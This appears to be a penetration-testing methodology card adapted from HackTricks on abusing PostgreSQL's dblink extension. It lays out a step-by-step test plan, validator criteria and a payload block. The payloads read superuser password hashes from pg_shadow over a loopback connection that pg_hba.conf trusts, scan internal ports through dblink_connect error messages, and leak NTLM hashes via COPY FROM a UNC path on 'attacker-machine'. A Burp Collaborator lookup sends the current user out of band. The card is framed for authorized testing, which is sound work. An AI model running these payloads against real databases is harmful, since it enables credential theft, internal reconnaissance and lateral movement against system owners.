# PostgreSQL dblink Privesc, Port Scan & NTLM Leak

`pentesting-web/sql-injection/postgresql-injection/network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/postgresql-injection/network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md)

> From a PostgreSQL injection/foothold, load the dblink extension to escalate via trust-misconfigured pg_hba.conf loopback connections, use dblink_connect errors as a port-scan oracle, and force the Windows service account into SMB auth against an attacker UNC path to leak NTLM hashes.

## Fire when you see (fingerprints)
- PostgreSQL backend (>=9.1 for CREATE EXTENSION dblink), SQL injection or direct DB role access
- pg_hba.conf lines: 'local all all trust' or 'host all all 127.0.0.1/32 trust'
- Windows-hosted PostgreSQL (for COPY FROM UNC / NTLM leak)
- DB role permitted to CREATE EXTENSION / run server-side COPY


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* PostgreSQL backend via SQLi or direct role access, PG≥9.1 · *do:* confirm via PG-shaped error / version() banner · *expect:* "PostgreSQL" / pg error grammar · *→* pass: P1 · fail: not PG (if MySQL, use mysql-ssrf card), stop.
- [P0.2] stand up controlled Responder/SMB listener (445) + Burp Collaborator (OOB); proxy on; baseline.

**P1 · Surface mapping**
- [P1.1] *do:* fingerprint DB host OS · *expect:* Windows → COPY-FROM-UNC NTLM leak available; any OS → dblink loopback privesc + port-scan oracle.
- [P1.2] *do:* probe role privileges — can the role CREATE EXTENSION / run server-side COPY; is dblink_connect_u granted from PUBLIC (revoked by default) · *expect:* privilege map gating P2/P4.

**P2 · Detection probes**
- [P2.1] *trigger:* role may CREATE EXTENSION · *do:* `CREATE EXTENSION dblink;` · *expect:* succeeds (no permission error) = dblink usable · *→* pass: P3 · fail: no dblink → COPY-UNC path only (skip to P4.3).
- [P2.2] *trigger:* dblink loaded · *do:* SHOW hba_file; then dblink('host=127.0.0.1 user=postgres dbname=postgres','SELECT 1') · *expect:* loopback connect succeeds = `host all all 127.0.0.1/32 trust` misconfig present · *→* pass: P3.
- [P2.3] *trigger:* dblink loaded · *do:* dblink_connect('host=127.0.0.1 port=<P> connect_timeout=10') and read error DETAIL · *expect (the oracle):* `could not connect to server: Connection refused` = closed · `timeout expired` = filtered/open-HTTP · `received invalid response to SSL negotiation:` = HTTPS/TLS · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* calibrate the oracle — fire at one known-closed port vs one known-open internal port, requests otherwise identical · *expect:* DETAIL flips `Connection refused` ↔ `timeout expired` / SSL-negotiation deterministically · *→* pass: P4. Flip = real port oracle, not noise.

**P4 · Exploitation ladder**
- [P4.1] *trigger:* loopback trust (P2.2) · *do:* dblink as postgres → `select usename,passwd from pg_shadow` (use Payloads block) · *expect:* one superuser hash row · *→* P4.2. *floor:* read ONE hash as proof, STOP; crack offline only.
- [P4.2] *trigger:* oracle confirmed (P3.1) · *do:* sweep a SMALL set of internal ports/hosts via the DETAIL oracle · *expect:* reachability map (SSRF-like internal recon) · *→* P4.3. *floor:* low volume, a handful of ports on internal ranges — STOP at the trend that proves reach; never a mass or looping scan (DoS/noise).
- [P4.3] *trigger:* Windows host + server-side COPY allowed · *do:* `COPY test FROM E'\\\\<you>\\share\\x'` · *expect:* PG service-account NetNTLM at Responder · *→* P5. *floor:* one hash, STOP; no relay at prod.

**P5 · Escalation & chaining**
- [P5.1] *trigger:* static UNC path blocked/limited · *do:* SECURITY DEFINER plpgsql building a dynamic COPY to `<user>.<id>.burpcollaborator.net` (Payloads block) · *expect:* OOB DNS/SMB callback carrying the current user · *→* ceiling. *floor:* one callback proves it, STOP.
- [P5.2] *do:* pg_shadow hashes → crack/reuse → DB superuser; captured NetNTLM → relay/lateral · *expect:* escalation path · *→* REFERENCE only unless operator fires. Chain: port oracle = internal-recon pivot (SSRF-like); parallels mysql-ssrf.md NTLM primitive.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture CREATE EXTENSION result, SHOW hba_file, dblink loopback resp, per-port DETAIL strings, one redacted pg_shadow row, Responder log, Collaborator hit. Run the 8-gate. Severity = ceiling shown (internal recon < cred/NTLM leak < loopback privesc to superuser).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. trust not set, CREATE EXTENSION denied, 445 egress-filtered) + evidence ref to this card's Live results and engagement memory — refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** one of three deterministic signals, each on one changed variable vs a calibrated control — (a) port oracle: the `dblink_connect` error DETAIL flips deterministically between a known-closed and a known-open internal port, requests otherwise identical (a flip is a real SSRF-like reach, not noise); (b) loopback-trust privesc: a dblink loopback connection as `postgres` returns a row the injected role is NOT authorized to read (one `pg_shadow` hash row), proving `host all all 127.0.0.1/32 trust` is reachable; (c) NTLM/OOB: a unique-token DNS/SMB callback at your listener fired only by the server-side `COPY … FROM E'\\\\…'`, carrying the PG service account — a bare DNS/connect hit is reachability only; the NetNTLM challenge-response is the auth proof.
- **Success shapes:** port DETAIL set — `could not connect … Connection refused` (closed) · `timeout expired` (filtered OR open-HTTP — same string, ambiguous) · `received invalid response to SSL negotiation:` (HTTPS/TLS); privesc — `CREATE EXTENSION dblink` succeeds (role privileged, PG≥9.1) then dblink loopback as postgres over `local`/`host … trust`, `dblink_connect_u()` only if an admin granted it (PUBLIC-revoked by default); NTLM (Windows host + role permitted server-side COPY + outbound 445) — `COPY test FROM E'\\\\<you>\\share\\x'`, or a `SECURITY DEFINER` plpgsql building a dynamic `COPY … FROM E'\\\\<user>.<id>.<collab>\\…'` to carry the current user OOB past a static-path block. Reject `CREATE EXTENSION` permission-denied / trust not set / 445 egress-filtered as blocked-by-control (not "not vulnerable"), and a DNS hit read as NTLM auth.
- **Benign proof (floor):** sweep only a SMALL handful of internal ports — stop at the trend that proves reach, never a mass/looping scan (DoS/noise); read ONE `pg_shadow` hash row as proof then STOP, crack offline only; capture ONE NetNTLM hash, no relay at prod; one OOB callback proves the COPY primitive.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: internal port-scan reach (SSRF-like recon) = Medium, rising to High when a meaningful internal service responds; NetNTLM / `pg_shadow`-hash leak = High (cred-leak); loopback-trust privesc to DB superuser = Critical (full-DB takeover on controlled scope).
- **Fallback:** clean deterministic oracle (DETAIL-string flip / unauthorized row returned / unique-token OOB callback); the privesc's boundary judgment grounded in the per-role access map (`pg_shadow` read by a non-super role breaks a documented boundary).

**Dedup:** mixed — collapse-by-root-cause for the internal port-scan reachability map (one dblink SSRF-like primitive → one finding + the reachable-host/port count) · per-input for the loopback-privesc and COPY-UNC NTLM-leak sink (per injection sink / COPY target); key = {dblink primitive} for the former, {injection route-template × param → dblink/COPY} for the latter (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- CREATE EXTENSION dblink; (needs required role privilege, PG >=9.1)
- Confirm active HBA path with SHOW hba_file; common Debian/Ubuntu path /etc/postgresql/<major>/main/pg_hba.conf
- dblink_connect error differences form a crude port oracle (distinct messages for closed vs filtered/timeout vs HTTP vs HTTPS targets)
- dblink_connect_u() execution is revoked from PUBLIC by default (lets non-superusers use auth methods exposing server creds) — usable only if a privileged admin granted it


## Exploitation
- Privesc via trust HBA + dblink: SELECT * FROM dblink('host=127.0.0.1 user=postgres dbname=postgres','SELECT ...') RETURNS (result TEXT) — connect as postgres over trusted loopback to read data you shouldn't access (e.g. pg_shadow usename/passwd)
- Port scan: SELECT * FROM dblink_connect('host=<ip> port=<port> ... connect_timeout=10') and read error DETAIL to distinguish open/closed/filtered and HTTP vs HTTPS services
- NTLM leak (Windows): COPY test FROM E'\\\\attacker-machine\\footestbar.txt' makes the service account attempt SMB auth to the attacker UNC path -> capture with Responder


## Escalation
- Loopback-trust dblink -> dump pg_shadow password hashes -> crack/reuse for DB superuser
- Port oracle -> map internal network reachable from the DB host (SSRF-like internal recon)
- COPY-to-UNC NTLM capture -> relay/crack NetNTLM for lateral movement / privilege escalation


## Bypasses
- dblink loopback connection reuses established trust to reach 'any user' access permitted by 'host all all 127.0.0.1/32 trust'
- PL/pgSQL SECURITY DEFINER function builds dynamic COPY to exfiltrate current user to an external Burp Collaborator host, working around static-path limits


## Payloads
```
CREATE EXTENSION dblink;
SELECT * FROM dblink('host=127.0.0.1 user=postgres dbname=postgres','select usename, passwd from pg_shadow') RETURNS (result1 TEXT, result2 TEXT);
SELECT * FROM dblink_connect('host=216.58.212.238 port=443 user=name password=secret dbname=abc connect_timeout=10');
COPY test FROM E'\\\\attacker-machine\\footestbar.txt';
SECURITY DEFINER plpgsql: build COPY test(retval) FROM E'\\\\'||userval||'.xxxx.burpcollaborator.net\\test.txt' to exfil current user OOB
```


## Tools
- Responder (or equivalent SMB listener) for NTLM capture
- Burp Collaborator (OOB exfil via crafted COPY FROM UNC hostname)


## Notes
- pg_hba.conf is readable only by postgres user/group and writable only by postgres user; local-trust is commonly left during password recovery so it is sometimes found in the wild
- Local-trust privesc is useful mainly when you already have a shell on the victim to reach the DB socket
- NTLM/UNC leak requires a role allowed to run the server-side COPY and outbound SMB reachability
- dblink_connect_u() can expose server credentials via permitted auth methods — hence PUBLIC revocation by default


## Related
- pentesting-web/sql-injection/postgresql-injection/ (PostgreSQL injection techniques)
